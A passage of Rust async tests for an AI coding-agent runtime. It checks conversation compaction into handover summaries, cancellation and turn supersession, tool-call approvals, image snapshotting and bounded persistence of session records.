                events.extend([usage.clone(), usage]);
            }
            Ok(events)
        });
        let runtime =
            AgentRuntime::with_config(client, ToolRegistry::default(), AgentConfig::builtin());
        for index in 0..6 {
            let mut rx = runtime.submit_user(format!("prompt {index}")).await;
            drain(&mut rx).await;
        }
        let before = runtime.session_messages().await;
        let outcome = compact(&runtime, None).await;
        match reason {
            "length" => {
                let report = folded(outcome);
                assert!(report.cut_short);
                assert!(report.summary.starts_with("# handover"));
                assert!(
                    report
                        .summary
                        .ends_with(crate::compaction::HANDOVER_CUT_SHORT_NOTE)
                );
            }
            "stop" => {
                let report = folded(outcome);
                assert!(!report.cut_short);
                assert_eq!(report.summary, "# handover");
            }
            _ => {
                assert!(
                    matches!(outcome, CompactNowOutcome::Failed(message) if message.contains(reason))
                );
                assert_eq!(runtime.session_messages().await, before);
            }
        }
        assert_eq!(
            runtime.state.lock().await.session_cache_hit_tokens,
            if completion_tokens.is_some() { 7 } else { 0 }
        );
    }
}

/// A turn that lands while `/compact` writes its summary is kept: the plan's
/// indices still name the same archived entries, and the new ones belong to
/// the kept tail. Comparing the whole list used to throw the summary away for
/// any append at all.
#[tokio::test]
async fn a_turn_that_lands_while_compact_writes_is_kept() {
    struct GatedHandoverClient {
        started: Arc<tokio::sync::Notify>,
        gate: Arc<tokio::sync::Notify>,
    }

    #[async_trait::async_trait]
    impl LlmClient for GatedHandoverClient {
        fn provider_name(&self) -> &'static str {
            "gated"
        }

        fn model(&self) -> &str {
            "gated"
        }

        async fn stream_chat(&self, request: ChatRequest) -> AgentResult<AgentEventStream> {
            if !is_handover_request(&request) {
                let stream = try_stream! {
                    for event in ok_turn() {
                        yield event;
                    }
                };
                return Ok(Box::pin(stream));
            }
            self.started.notify_one();
            let gate = Arc::clone(&self.gate);
            let stream = try_stream! {
                gate.notified().await;
                yield AgentEvent::TextDelta { text: "# handover".to_string() };
                yield AgentEvent::finish("stop");
            };
            Ok(Box::pin(stream))
        }
    }

    let started = Arc::new(tokio::sync::Notify::new());
    let gate = Arc::new(tokio::sync::Notify::new());
    let runtime = AgentRuntime::with_config(
        GatedHandoverClient {
            started: Arc::clone(&started),
            gate: Arc::clone(&gate),
        },
        ToolRegistry::default(),
        crate::config::AgentConfig::builtin(),
    );
    for index in 0..6 {
        let mut rx = runtime.submit_user(format!("prompt {index}")).await;
        drain(&mut rx).await;
    }
    let compacting = {
        let runtime = runtime.clone();
        tokio::spawn(async move { compact(&runtime, None).await })
    };
    started.notified().await;
    let mut rx = runtime.submit_user("a late prompt").await;
    drain(&mut rx).await;
    gate.notify_one();

    let report = folded(compacting.await.unwrap());
    assert_eq!(report.summary, "# handover");
    let wire = runtime.session_messages().await;
    assert!(
        wire.iter()
            .any(|message| message.content.text() == "a late prompt"),
        "{wire:?}"
    );
    assert!(
        !wire
            .iter()
            .any(|message| message.content.text() == "prompt 0"),
        "{wire:?}"
    );
}

/// A fold's summary, its archived count and the summarizer's spend have to
/// land in the same saved record the entries do.
///
/// The summary request is billed to the session like any other, so a
/// `/compact` followed by a quit used to lose that spend from the file; a
/// resume then under-reported the session. The record was also assembled from
/// a snapshot taken before the state lock was released, so an entry another
/// front-end appended meanwhile could be written back over.
#[tokio::test]
async fn a_fold_saves_its_summary_and_cost_with_the_entries_it_describes() {
    let workspace = tempfile::tempdir().unwrap();
    let usage = Usage {
        prompt_tokens: Some(1244),
        completion_tokens: Some(5),
        prompt_cache_hit_tokens: Some(1234),
        ..Usage::default()
    };
    let expected_cost = crate::pricing::calculate_turn_cost(DEEPSEEK_V4_PRO, &usage);
    let (client, handovers) = HandoverClient::new(move |_| {
        Ok(vec![
            AgentEvent::TextDelta {
                text: "# handover".to_string(),
            },
            AgentEvent::finish("stop"),
            AgentEvent::Usage {
                usage: usage.clone(),
            },
        ])
    });
    let store = crate::session_store::JsonSessionStore::for_workspace(workspace.path()).unwrap();
    let record = crate::session_store::SessionRecord::new(workspace.path().to_path_buf(), "system");
    let id = record.id.clone();
    let runtime = AgentRuntime::from_session_record(
        client,
        ToolRegistry::default(),
        record,
        store,
        AgentConfig {
            model: DEEPSEEK_V4_PRO.into(),
            ..AgentConfig::builtin()
        },
    );
    for index in 0..6 {
        let mut rx = runtime.submit_user(format!("prompt {index}")).await;
        drain(&mut rx).await;
    }
    let report = folded(compact(&runtime, None).await);
    assert!(report.archived_entries > 0);
    assert_eq!(*handovers.lock().unwrap(), 1);

    // Deliberately no `shutdown()`: that persists everything, and the case
    // pinned here is the process going away right after the fold. The wait is
    // generous (5s) because the save is asynchronous and a two-core CI runner
    // runs this whole suite in parallel.
    let store = crate::session_store::JsonSessionStore::for_workspace(workspace.path()).unwrap();
    let mut saved = None;
    for _ in 0..500 {
        if let Ok(record) = store.load(&id)
            && record.summary.is_some()
        {
            saved = Some(record);
            break;
        }
        tokio::time::sleep(std::time::Duration::from_millis(10)).await;
    }
    let saved = saved.expect("the fold's save reached the store");
    assert_eq!(saved.summary.as_deref(), Some("# handover"));
    assert!(
        saved
            .compaction
            .as_deref()
            .is_some_and(|label| label.starts_with("archived=")),
        "{:?}",
        saved.compaction
    );
    assert!(
        !saved.entries.is_empty(),
        "the summary was saved over an empty transcript"
    );
    assert_eq!(
        saved.session_cache_hit_tokens, 1234,
        "the summarizer's usage is session spend and has to be in the file"
    );
    assert!((saved.session_cost.usd - expected_cost.usd).abs() < f64::EPSILON);
}

/// A cancelled turn's loop, still on its way out of a threshold fold when the
/// next turn begins (the HTTP server starts a new prompt that way), cannot
/// spend the next turn's one fold. A flag `begin_turn` reset was set again by
/// the old loop on its way out, and the new turn never compacted.
#[tokio::test]
async fn a_cancelled_turn_cannot_spend_the_next_turns_threshold_fold() {
    use std::sync::atomic::{AtomicBool, Ordering};

    struct StallableHandover {
        stall: Arc<AtomicBool>,
        started: Arc<tokio::sync::Notify>,
        handovers: Arc<Mutex<usize>>,
    }

    #[async_trait::async_trait]
    impl LlmClient for StallableHandover {
        fn provider_name(&self) -> &'static str {
            "stallable"
        }

        fn model(&self) -> &str {
            "stallable"
        }

        async fn stream_chat(&self, request: ChatRequest) -> AgentResult<AgentEventStream> {
            let events = if is_handover_request(&request) {
                *self.handovers.lock().unwrap() += 1;
                if self.stall.load(Ordering::SeqCst) {
                    self.started.notify_one();
                    let stream = try_stream! {
                        std::future::pending::<()>().await;
                        yield AgentEvent::finish("stop");
                    };
                    return Ok(Box::pin(stream));
                }
                handover_reply("# handover\n- ok")
            } else {
                ok_turn()
            };
            let stream = try_stream! {
                for event in events {
                    yield event;
                }
            };
            Ok(Box::pin(stream))
        }
    }

    let stall = Arc::new(AtomicBool::new(false));
    let started = Arc::new(tokio::sync::Notify::new());
    let handovers = Arc::new(Mutex::new(0));
    let config = crate::config::AgentConfig {
        compaction_threshold: Some(1),
        ..crate::config::AgentConfig::builtin()
    };
    let runtime = AgentRuntime::with_config(
        StallableHandover {
            stall: Arc::clone(&stall),
            started: Arc::clone(&started),
            handovers: Arc::clone(&handovers),
        },
        ToolRegistry::default(),
        config,
    );
    for index in 0..6 {
        let mut rx = runtime.submit_user(format!("prompt {index}")).await;
        drain(&mut rx).await;
    }
    stall.store(true, Ordering::SeqCst);
    let mut first = runtime.submit_user("turn A").await;
    started.notified().await;
    // The next prompt begins while turn A waits on its summarizer: its token
    // is cancelled, and its loop leaves the fold after B has begun.
    runtime.begin_turn("turn B").await.unwrap();
    drain(&mut first).await;
    stall.store(false, Ordering::SeqCst);
    let before = *handovers.lock().unwrap();
    let mut second = runtime.drive_turn().await;
    let events = drain(&mut second).await;
    assert_eq!(
        *handovers.lock().unwrap() - before,
        1,
        "turn B tried its own threshold fold: {events:?}"
    );
}

/// A summarizer stream that stops without its closing chunk ended mid-reply:
/// the fragment is not folded as if it were a summary.
#[tokio::test]
async fn a_summary_stream_that_never_finished_is_no_summary() {
    let (client, _handovers) = HandoverClient::new(|_| {
        Ok(vec![AgentEvent::TextDelta {
            text: "# handover\n## 已完成 / Done so far\n- half of the".to_string(),
        }])
    });
    let runtime = AgentRuntime::with_config(
        client,
        ToolRegistry::default(),
        crate::config::AgentConfig::builtin(),
    );
    for index in 0..6 {
        let mut rx = runtime.submit_user(format!("prompt {index}")).await;
        drain(&mut rx).await;
    }
    let before = runtime.session_messages().await;
    let outcome = compact(&runtime, None).await;
    assert!(
        matches!(&outcome, CompactNowOutcome::Failed(reason) if reason.contains("ended before")),
        "{outcome:?}"
    );
    assert_eq!(runtime.session_messages().await, before);
}

/// A summary past the length cap keeps its cut-short note inside the cap, so
/// the next fold — which carries the summary clipped to that cap — keeps it.
#[tokio::test]
async fn the_cut_short_note_fits_inside_the_cap() {
    let (client, _handovers) = HandoverClient::new(|_| {
        Ok(handover_reply(&format!(
            "# handover\n{}",
            "- 很长的一行事实\n".repeat(3_000)
        )))
    });
    let runtime = AgentRuntime::with_config(
        client,
        ToolRegistry::default(),
        crate::config::AgentConfig::builtin(),
    );
    for index in 0..6 {
        let mut rx = runtime.submit_user(format!("prompt {index}")).await;
        drain(&mut rx).await;
    }
    let report = folded(compact(&runtime, None).await);
    assert!(report.cut_short);
    assert!(
        report.summary.chars().count() <= crate::compaction::MAX_HANDOVER_SUMMARY_CHARS,
        "{} chars",
        report.summary.chars().count()
    );
    assert!(
        report
            .summary
            .ends_with(crate::compaction::HANDOVER_CUT_SHORT_NOTE)
    );
}

/// A cancel that lands while the summary is finishing still means "stop":
/// the summary that came back with it is not folded in.
#[tokio::test]
async fn a_cancel_as_the_summary_finishes_folds_nothing() {
    struct CancellingSummaryClient {
        cancel: tokio_util::sync::CancellationToken,
    }

    #[async_trait::async_trait]
    impl LlmClient for CancellingSummaryClient {
        fn provider_name(&self) -> &'static str {
            "cancelling"
        }

        fn model(&self) -> &str {
            "cancelling"
        }

        async fn stream_chat(&self, request: ChatRequest) -> AgentResult<AgentEventStream> {
            let summarizer = is_handover_request(&request);
            let cancel = self.cancel.clone();
            let stream = try_stream! {
                if summarizer {
                    yield AgentEvent::TextDelta { text: "# handover".to_string() };
                    // The press lands in the same poll that delivers the end
                    // of the summary.
                    cancel.cancel();
                } else {
                    yield AgentEvent::TextDelta { text: "ok".to_string() };
                }
                yield AgentEvent::finish("stop");
            };
            Ok(Box::pin(stream))
        }
    }

    let cancel = tokio_util::sync::CancellationToken::new();
    let runtime = AgentRuntime::with_config(
        CancellingSummaryClient {
            cancel: cancel.clone(),
        },
        ToolRegistry::default(),
        crate::config::AgentConfig::builtin(),
    );
    for index in 0..6 {
        let mut rx = runtime.submit_user(format!("prompt {index}")).await;
        drain(&mut rx).await;
    }
    let before = runtime.session_messages().await;
    let outcome = runtime.compact_now(None, &cancel).await;
    assert_eq!(outcome, CompactNowOutcome::Cancelled);
    assert_eq!(runtime.session_messages().await, before);
}

// The fixture has already observed an approval event; fetch its identity without
// duplicating extraction boilerplate in behavioral tests unrelated to replay.
async fn submit_pending_approval(
    runtime: &AgentRuntime,
    decision: ApprovalDecision,
) -> RuntimeEventReceiver {
    submit_pending_approval_with_denial_note(runtime, decision, None).await
}

async fn submit_pending_approval_with_denial_note(
    runtime: &AgentRuntime,
    decision: ApprovalDecision,
    note: Option<String>,
) -> RuntimeEventReceiver {
    let approval_id = runtime
        .state
        .lock()
        .await
        .pending
        .as_ref()
        .expect("pending approval")
        .approval_id
        .clone();
    runtime
        .submit_approval_with_denial_note(&approval_id, decision, note)
        .await
        .expect("current approval")
}

#[tokio::test]
async fn turn_handle_keeps_one_stream_across_approvals_and_uses_the_real_limit_reason() {
    for (cap, expected) in [(1, FinishReason::StepLimit), (2, FinishReason::Completed)] {
        let client = ScriptedClient::new(vec![
            vec![
                AgentEvent::ToolCallDelta {
                    delta: tool_call_delta("call_1", MockEchoTool::NAME, r#"{"message":"hi"}"#),
                },
                AgentEvent::finish("tool_calls"),
            ],
            ok_turn(),
        ]);
        let mut config = AgentConfig::builtin();
        config.turn_steps = cap;
        let runtime = AgentRuntime::with_config(client, ToolRegistry::with_mock_tools(), config);
        let mut turn = runtime.start_turn("echo once").await;
        let id = turn.id().clone();
        let mut approvals = 0;
        tokio::time::timeout(std::time::Duration::from_secs(5), async {
            while let Some(event) = turn.recv().await {
                if let Some(event_id) = event.turn_id() {
                    assert_eq!(event_id, &id);
                }
                if let RuntimeEvent::ApprovalRequired { request, .. } = event {
                    approvals += 1;
                    turn.approve(&request.approval_id, ApprovalDecision::Approved, None)
                        .await
                        .unwrap();
                }
            }
        })
        .await
        .expect("approval must resume on the original stream");
        assert_eq!(approvals, 1);
        assert_eq!(
            turn.outcome().unwrap().reason,
            expected,
            "finishing exactly at the cap is success"
        );
    }
}

#[tokio::test]
async fn turn_handle_receives_parked_cancellation_and_supersession() {
    for supersede in [false, true] {
        let client = ScriptedClient::new(vec![
            vec![
                AgentEvent::ToolCallDelta {
                    delta: tool_call_delta("call_1", MockEchoTool::NAME, r#"{"message":"hi"}"#),
                },
                AgentEvent::finish("tool_calls"),
            ],
            ok_turn(),
        ]);
        let runtime = AgentRuntime::new(client, ToolRegistry::with_mock_tools());
        let mut turn = runtime.start_turn("park here").await;
        while let Some(event) = turn.recv().await {
            if matches!(event, RuntimeEvent::ApprovalRequired { .. }) {
                break;
            }
        }
        if supersede {
            let mut next = runtime.start_turn("new turn").await;
            while next.recv().await.is_some() {}
            assert_eq!(next.outcome().unwrap().reason, FinishReason::Completed);
        } else {
            turn.cancel().await;
        }
        tokio::time::timeout(std::time::Duration::from_secs(5), async {
            while turn.recv().await.is_some() {}
        })
        .await
        .unwrap();
        assert_eq!(turn.outcome().unwrap().reason, FinishReason::Cancelled);
    }
}

#[tokio::test]
async fn turn_handle_provider_panic_has_a_terminal_outcome() {
    struct PanickingClient;
    #[async_trait::async_trait]
    impl LlmClient for PanickingClient {
        fn provider_name(&self) -> &'static str {
            "panic-test"
        }
        fn model(&self) -> &str {
            "panic-test"
        }
        async fn stream_chat(&self, _: ChatRequest) -> AgentResult<AgentEventStream> {
            panic!("provider test panic")
        }
    }
    let runtime = AgentRuntime::new(PanickingClient, ToolRegistry::default());
    let mut turn = runtime.start_turn("hello").await;
    tokio::time::timeout(std::time::Duration::from_secs(5), async {
        while turn.recv().await.is_some() {}
    })
    .await
    .expect("panic must not strand the stable event stream");
    assert_eq!(turn.outcome().unwrap().reason, FinishReason::Failed);
    assert!(runtime.live_turn_id().await.is_none());
}

#[tokio::test]
async fn stale_bootstrap_never_drives_or_cancels_its_successor() {
    let runtime = AgentRuntime::new(
        ScriptedClient::new(vec![ok_turn()]),
        ToolRegistry::default(),
    );
    let previous = runtime.begin_turn("disconnected request").await.unwrap();
    let successor = runtime.begin_turn("new request").await.unwrap();
    let mut abandoned = runtime.drive_turn_handle(previous).await;
    assert!(matches!(
        abandoned.recv().await,
        Some(RuntimeEvent::TurnCancelled { .. })
    ));
    drop(abandoned);
    assert_eq!(runtime.live_turn_id().await, Some(successor.clone()));
    let mut current = runtime.drive_turn_handle(successor).await;
    while current.recv().await.is_some() {}
    assert_eq!(current.outcome().unwrap().reason, FinishReason::Completed);
}

#[tokio::test]
async fn aborting_start_during_persistence_cancels_the_bootstrap_before_model_work() {
    let workspace = tempfile::tempdir().unwrap();
    let requests = Arc::new(Mutex::new(Vec::new()));
    let client = CapturingClient {
        scripts: Mutex::new(vec![ok_turn()]),
        requests: requests.clone(),
    };
    let runtime = AgentRuntime::with_new_session(
        client,
        ToolRegistry::default(),
        "system",
        workspace.path(),
        &AgentConfig::builtin(),
    )
    .unwrap();
    let record = runtime.persistence.as_ref().unwrap().record.clone();
    let blocked = record.lock().await;
    let startup = tokio::spawn({
        let runtime = runtime.clone();
        async move { runtime.start_turn("disconnected during save").await }
    });
    tokio::time::timeout(std::time::Duration::from_secs(5), async {
        while runtime.live_turn_id().await.is_none() {
            tokio::task::yield_now().await;
        }
    })
    .await
    .unwrap();
    startup.abort();
    assert!(matches!(startup.await, Err(error) if error.is_cancelled()));
    drop(blocked);
    tokio::time::timeout(std::time::Duration::from_secs(5), async {
        while runtime.live_turn_id().await.is_some() {
            tokio::task::yield_now().await;
        }
    })
    .await
    .expect("detached bootstrap must settle its cancelled turn");
    assert!(
        requests.lock().unwrap().is_empty(),
        "disconnected bootstrap must not reach the model"
    );
}

#[test]
fn image_preparation_is_released_on_cancel_replacement_or_dropped_submission() {
    #[derive(Clone, Copy)]
    enum Stop {
        Cancel,
        Supersede,
        DropSubmit,
        DropBegin,
        DropStart,
    }
    for stop in [
        Stop::Cancel,
        Stop::Supersede,
        Stop::DropSubmit,
        Stop::DropBegin,
        Stop::DropStart,
    ] {
        let directory = tempfile::tempdir().unwrap();
        let workspace = directory.path().canonicalize().unwrap();
        let source = workspace.join("queued.gif");
        std::fs::write(&source, b"GIF89a-queued").unwrap();
        tokio::runtime::Builder::new_current_thread()
            .enable_all()
            .max_blocking_threads(1)
            .build()
            .unwrap()
            .block_on(async {
                let (started, occupied) = tokio::sync::oneshot::channel();
                let (release, blocked) = std::sync::mpsc::channel();
                let blocker = tokio::task::spawn_blocking(move || {
                    started.send(()).unwrap();
                    let _ = blocked.recv();
                });
                occupied.await.unwrap();

                let requests = Arc::new(Mutex::new(Vec::new()));
                let runtime = AgentRuntime::new(
                    CapturingClient {
                        scripts: Mutex::new(vec![ok_turn()]),
                        requests: Arc::clone(&requests),
                    },
                    ToolRegistry::default(),
                )
                .with_image_workspace(workspace.clone());
                let cancel = CancellationToken::new();
                let old = tokio::spawn({
                    let runtime = runtime.clone();
                    let cancel = cancel.clone();
                    let prompt = UserTurn::with_labeled_images(
                        "[image #1 GIF] first",
                        vec![(UserImage::File(source.clone()), "[image #1 GIF]".into())],
                    );
                    async move {
                        match stop {
                            Stop::DropSubmit => {
                                runtime.submit_user(prompt).await;
                            }
                            Stop::DropBegin => {
                                runtime.begin_turn(prompt).await.unwrap();
                            }
                            Stop::DropStart => {
                                drop(runtime.start_turn(prompt).await);
                            }
                            Stop::Cancel | Stop::Supersede => {
                                let mut turn =
                                    runtime.start_turn_cancellable(prompt, &cancel).await;
                                while turn.recv().await.is_some() {}
                                assert_eq!(turn.outcome().unwrap().reason, FinishReason::Cancelled);
                            }
                        }
                    }
                });
                tokio::time::timeout(std::time::Duration::from_secs(5), async {
                    while runtime.live_turn_id().await.is_none() {
                        tokio::task::yield_now().await;
                    }
                })
                .await
                .expect("turn ownership must be established before the image worker runs");

                let next = match stop {
                    Stop::Supersede => Some(runtime.start_turn("continue").await),
                    Stop::Cancel => {
                        cancel.cancel();
                        None
                    }
                    Stop::DropBegin | Stop::DropSubmit | Stop::DropStart => {
                        old.abort();
                        None
                    }
                };
                tokio::time::timeout(std::time::Duration::from_secs(5), async {
                    let result = old.await;
                    if matches!(stop, Stop::DropBegin | Stop::DropSubmit | Stop::DropStart) {
                        assert!(result.unwrap_err().is_cancelled());
                    } else {
                        result.unwrap();
                    }
                    if next.is_none() {
                        while runtime.live_turn_id().await.is_some() {
                            tokio::task::yield_now().await;
                        }
                        assert!(runtime.is_idle());
                        assert_eq!(runtime.unsent_messages().await.len(), 1);
                    }
                })
                .await
                .expect("cancellation must settle even while the image worker is queued");
                let mut next = match next {
                    Some(next) => next,
                    None => runtime.start_turn("continue").await,
                };
                while next.recv().await.is_some() {}
                assert_eq!(next.outcome().unwrap().reason, FinishReason::Completed);
                let drafts = runtime.unsent_messages().await;
                assert_eq!(drafts.len(), 1);
                let draft = drafts[0].unsent.as_ref().unwrap();
                assert_eq!(draft.missing_image_labels, ["[image #1 GIF]"]);
                {
                    let requests = requests.lock().unwrap();
                    assert_eq!(requests.len(), 1);
                    assert_eq!(requests[0]["messages"].as_array().unwrap().len(), 1);
                    assert_eq!(requests[0]["messages"][0]["content"], "continue");
                }
                release.send(()).unwrap();
                blocker.await.unwrap();
            });
        assert!(!workspace.join(".deep-code/images").exists());
    }
}

#[tokio::test]
async fn user_images_are_snapshotted_before_the_first_request() {
    let directory = tempfile::tempdir().unwrap();
    let workspace = directory.path().canonicalize().unwrap();
    let source = workspace.join("attachment.gif");
    let original = b"GIF89a-original-observation";
    std::fs::write(&source, original).unwrap();
    let requests = Arc::new(Mutex::new(Vec::new()));
    let runtime = AgentRuntime::with_system_prompt(
        CapturingClient {
            scripts: Mutex::new(vec![ok_turn()]),
            requests: requests.clone(),
        },
        ToolRegistry::default(),
        "system",
        AgentConfig {
            model: DEEPSEEK_FLASH.into(),
            ..AgentConfig::builtin()
        },
        false,
    )
    .with_image_workspace(&workspace);

    runtime
        .begin_turn(UserTurn::with_images("observe", vec![source.clone()]))
        .await
        .unwrap();
    std::fs::write(&source, b"GIF89a-new-file-contents").unwrap();
    let mut receiver = runtime.drive_turn().await;
    let events = drain(&mut receiver).await;
    assert!(
        !events
            .iter()
            .any(|event| matches!(event, RuntimeEvent::Error { .. })),
        "{events:?}"
    );
    let messages = runtime.session_messages().await;
    let asset = messages
        .iter()
        .flat_map(|message| message.content.images())
        .find_map(|image| match image {
            crate::image::ImageRef::Asset(asset) => Some(asset),
            _ => None,
        })
        .expect("session retains an immutable asset");
    assert_eq!(asset.read().unwrap(), original);
    let requests = requests.lock().unwrap();
    assert_eq!(requests.len(), 1);
    assert_eq!(
        requests[0]["messages"][1]["content"][1]["image_url"]["url"],
        asset.data_url().unwrap()
    );
}

#[derive(Debug)]
struct ImageObservationTool(crate::image::ImageAsset);

#[async_trait::async_trait]
impl Tool for ImageObservationTool {
    type Params = AutoEchoParams;
    fn name(&self) -> &str {
        "read_file"
    }
    fn description(&self) -> &str {
        "Returns a captured observation."
    }
    async fn run(
        &self,
        _: Self::Params,
        _: &crate::tool::ToolCx,
    ) -> Result<crate::tool::ToolOutput, ToolError> {
        Ok(crate::tool::ToolOutput::observations(Content::new(vec![
            ContentBlock::Text {
                text: "capture begins".into(),
            },
            ContentBlock::Image {
                image: self.0.clone(),
            },
            ContentBlock::Text {
                text: "capture ends".into(),
            },
        ]))
        .with_details(serde_json::json!({"exit_code":0})))
    }
}

#[tokio::test]
async fn a_new_tool_image_is_delivered_when_flash_is_configured() {
    let directory = tempfile::tempdir().unwrap();
    let workspace = directory.path().canonicalize().unwrap();
    let asset = crate::image::snapshot_bytes(&workspace, b"GIF89a-captured").unwrap();
    let requests = Arc::new(Mutex::new(Vec::new()));
    let mut tools = ToolRegistry::default();
    tools.register(ImageObservationTool(asset.clone())).unwrap();
    let config = AgentConfig {
        model: DEEPSEEK_FLASH.into(),
        ..AgentConfig::builtin()
    };
    let runtime = AgentRuntime::with_new_session(
        CapturingClient {
            scripts: Mutex::new(vec![
                vec![
                    AgentEvent::ToolCallDelta {
                        delta: tool_call_delta("capture", "read_file", "{}"),
                    },
                    AgentEvent::finish("tool_calls"),
                ],
                ok_turn(),
                ok_turn(),
            ]),
            requests: requests.clone(),
        },
        tools,
        "system",
        &workspace,
        &config,
    )
    .unwrap();
    let mut receiver = runtime.submit_user("debug this architecture").await;
    let events = drain(&mut receiver).await;
    assert!(events.iter().any(|event| matches!(event,
        RuntimeEvent::ImageRequestPrepared { model, images, .. }
            if model == DEEPSEEK_FLASH && images.iter().any(|image| image.call_id.as_deref() == Some("capture") && image.included && image.observation_id.is_some())
    )), "next request must include the tool's image: {events:?}");
    {
        let requests = requests.lock().unwrap();
        assert_eq!(requests[0]["model"], DEEPSEEK_FLASH);
        assert_eq!(requests[1]["model"], DEEPSEEK_FLASH);
        let observation = requests[1]["messages"]
            .as_array()
            .unwrap()
            .iter()
            .find(|message| message["role"] == "tool")
            .unwrap();
        assert_eq!(observation["tool_call_id"], "capture");
        assert_eq!(observation["content"][0]["text"], "capture begins");
        assert_eq!(observation["content"][1]["type"], "image_url");
        assert_eq!(observation["content"][2]["text"], "capture ends");
    }
    let mut receiver = runtime.submit_user("debug a separate architecture").await;
    drain(&mut receiver).await;
    assert_eq!(
        requests.lock().unwrap()[2]["model"],
        DEEPSEEK_FLASH,
        "the next turn still uses the configured model"
    );
    let store = crate::session_store::JsonSessionStore::for_workspace(&workspace).unwrap();
    let saved = store.load(&runtime.session_id().await.unwrap()).unwrap();
    assert_eq!(saved.turns[0].image_requests.len(), 1);
    assert!(saved.turns[0].image_requests[0].images[0].included);
    let entry = saved
        .entries
        .iter()
        .find_map(|entry| match &entry.kind {
            crate::session_entry::EntryKind::Assistant { exchanges, .. } => exchanges
                .iter()
                .find_map(|exchange| exchange.result.as_ref()),
            _ => None,
        })
        .unwrap();
    assert_eq!(entry.details.as_ref().unwrap()["exit_code"], 0);
    assert_eq!(entry.content.images().next(), Some(&asset));
}

#[tokio::test]
async fn many_small_patches_in_one_turn_persist_bounded_details_and_recoverable_sources() {
    const EDITS: usize = 128;
    let directory = tempfile::tempdir().unwrap();
    let workspace = directory.path().canonicalize().unwrap();
    let mut original = "x".repeat(70 * 1024);
    original.push_str("TAIL0");
    std::fs::write(workspace.join("minified.txt"), &original).unwrap();
    let mut batch = Vec::new();
    for index in 0..EDITS {
        let arguments = serde_json::json!({
            "path": "minified.txt",
            "old": format!("TAIL{}", index % 2),
            "new": format!("TAIL{}", (index + 1) % 2),
        })
        .to_string();
        batch.push(AgentEvent::ToolCallDelta {
            delta: indexed_tool_call_delta(
                index as u32,
                &format!("edit_{index}"),
                "apply_patch",
                &arguments,
            ),
        });
    }
    batch.push(AgentEvent::finish("tool_calls"));
    let runtime = AgentRuntime::with_new_session(
        ScriptedClient::new(vec![batch, ok_turn()]),
        crate::workspace_tools::workspace_tool_registry(workspace.clone()).unwrap(),
        "system",
        &workspace,
        &AgentConfig::builtin(),
    )
    .unwrap()
    .with_permission_mode(SharedPermissionMode::new(
        crate::execution_policy::PermissionMode::AcceptEdits,
    ));
    let mut receiver = runtime
        .submit_user("Make these small edits in one turn")
        .await;
    let events = drain(&mut receiver).await;
    let live_details: Vec<_> = events
        .iter()
        .filter_map(|event| match event {
            RuntimeEvent::ToolCallFinished { result, .. } => {
                assert_eq!(result.status, ToolResultStatus::Success);
                Some(result.details.clone().unwrap())
            }
            _ => None,
        })
        .collect();
    assert_eq!(live_details.len(), EDITS);
    let id = runtime.session_id().await.unwrap();
    runtime.shutdown().await;
    let store = crate::JsonSessionStore::for_workspace(&workspace).unwrap();
    let saved = store.load(&id).unwrap();
    let stored_details: Vec<_> = saved
        .entries
        .iter()
        .flat_map(|entry| match &entry.kind {
            crate::EntryKind::Assistant { exchanges, .. } => exchanges
                .iter()
                .filter_map(|exchange| {
                    exchange
                        .result
                        .as_ref()
                        .and_then(|result| result.details.clone())
                })
                .collect::<Vec<_>>(),
            _ => Vec::new(),
        })
        .collect();
    assert_eq!(
        stored_details.len(),
        EDITS,
        "the latest results must survive restart"
    );
    assert_eq!(
        stored_details, live_details,
        "live and replay must use the same bounded details"
    );
    assert_eq!(
        std::fs::read_to_string(workspace.join("minified.txt")).unwrap(),
        original
    );
    let session_path = workspace
        .join(".deep-code/sessions")
        .join(format!("{}.json", id.as_str()));
    assert!(
        std::fs::metadata(session_path).unwrap().len()
            < crate::session_store::MAX_SESSION_FILE_BYTES
    );
    for details in &stored_details {
        assert!(serde_json::to_vec_pretty(details).unwrap().len() < 16 * 1024);
        let source = &details["details_storage"];
        assert_eq!(source["inline_truncated"], true);
        assert_eq!(source["complete"], true);
        assert!(source["error"].is_null());
        let path = source["path"]
            .as_str()
            .expect("full details must remain readable");
        let bytes = std::fs::read(workspace.join(path)).unwrap();
        assert_eq!(
            bytes.len() as u64,
            source["original_bytes"].as_u64().unwrap()
        );
        let full: serde_json::Value = serde_json::from_slice(&bytes).unwrap();
        assert!(full["edit"]["diff"].as_str().unwrap().len() >= 64 * 1024);
        assert_eq!(details["edit"]["truncated"], true);
    }
}

#[tokio::test]
async fn unsourced_details_survive_resume_and_subsequent_saves_without_losing_their_only_copy() {
    const EDITS: usize = 128;
    let directory = tempfile::tempdir().unwrap();
    let workspace = directory.path().canonicalize().unwrap();
    let store = crate::JsonSessionStore::for_workspace(&workspace).unwrap();
    let expected: Vec<_> = (0..EDITS)
        .map(|index| {
            serde_json::json!({"edit": {
                "path": format!("file_{index}.txt"),
                "diff": format!("-{}\n+{}\n", "a".repeat(7000), "b".repeat(7000)),
                "added": 1, "removed": 1, "truncated": false, "new_file": false,
            }})
        })
        .collect();
    assert!(expected.iter().all(|details| {
        serde_json::to_vec_pretty(details).unwrap().len() < 16 * 1024
            && details.get("details_storage").is_none()
    }));
    assert!(
        expected
            .iter()
            .map(|details| serde_json::to_vec(details).unwrap().len())
            .sum::<usize>()
            > crate::tool::details::PREVIEW_RETENTION_BYTES
    );
    let mut record = crate::SessionRecord::new(workspace.clone(), "system");
    let turn_id = TurnId::new();
    record.entries.extend([
        Arc::new(crate::SessionEntry::user("edit the files").with_turn_id(turn_id.clone())),
        Arc::new(
            crate::SessionEntry::assistant(
                "",
                None,
                expected
                    .iter()
                    .enumerate()
                    .map(|(index, details)| crate::ToolExchange {
                        call: tool_result::tool_call_payload(&ToolCall::new(
                            format!("existing_edit_{index}"),
                            "apply_patch",
                            serde_json::json!({
                                "path": format!("file_{index}.txt"), "old": "a", "new": "b",
                            }),
                        )),
                        result: Some(crate::ExchangeResult {
                            content: "edited".into(),
                            details: Some(details.clone()),
                            status: ToolResultStatus::Success,
                            asked: false,
                        }),
                    })
                    .collect(),
            )
            .with_turn_id(turn_id),
        ),
    ]);
    // This valid current-format fixture must reach resume with its unsourced
    // previews intact, before the current save path can apply retention.
    crate::session_integrity::ensure_key().unwrap();
    record.extra_roots_mac = crate::session_integrity::sign_roots(
        record.id.as_str(),
        &record.workspace,
        &record.extra_roots,
    );
    record.record_mac = crate::session_integrity::sign_record(&mut record);
    assert!(record.record_mac.is_some());
    let id = record.id.clone();
    let encoded = serde_json::to_vec_pretty(&record).unwrap();
    assert!(encoded.len() < crate::session_store::MAX_SESSION_FILE_BYTES as usize);
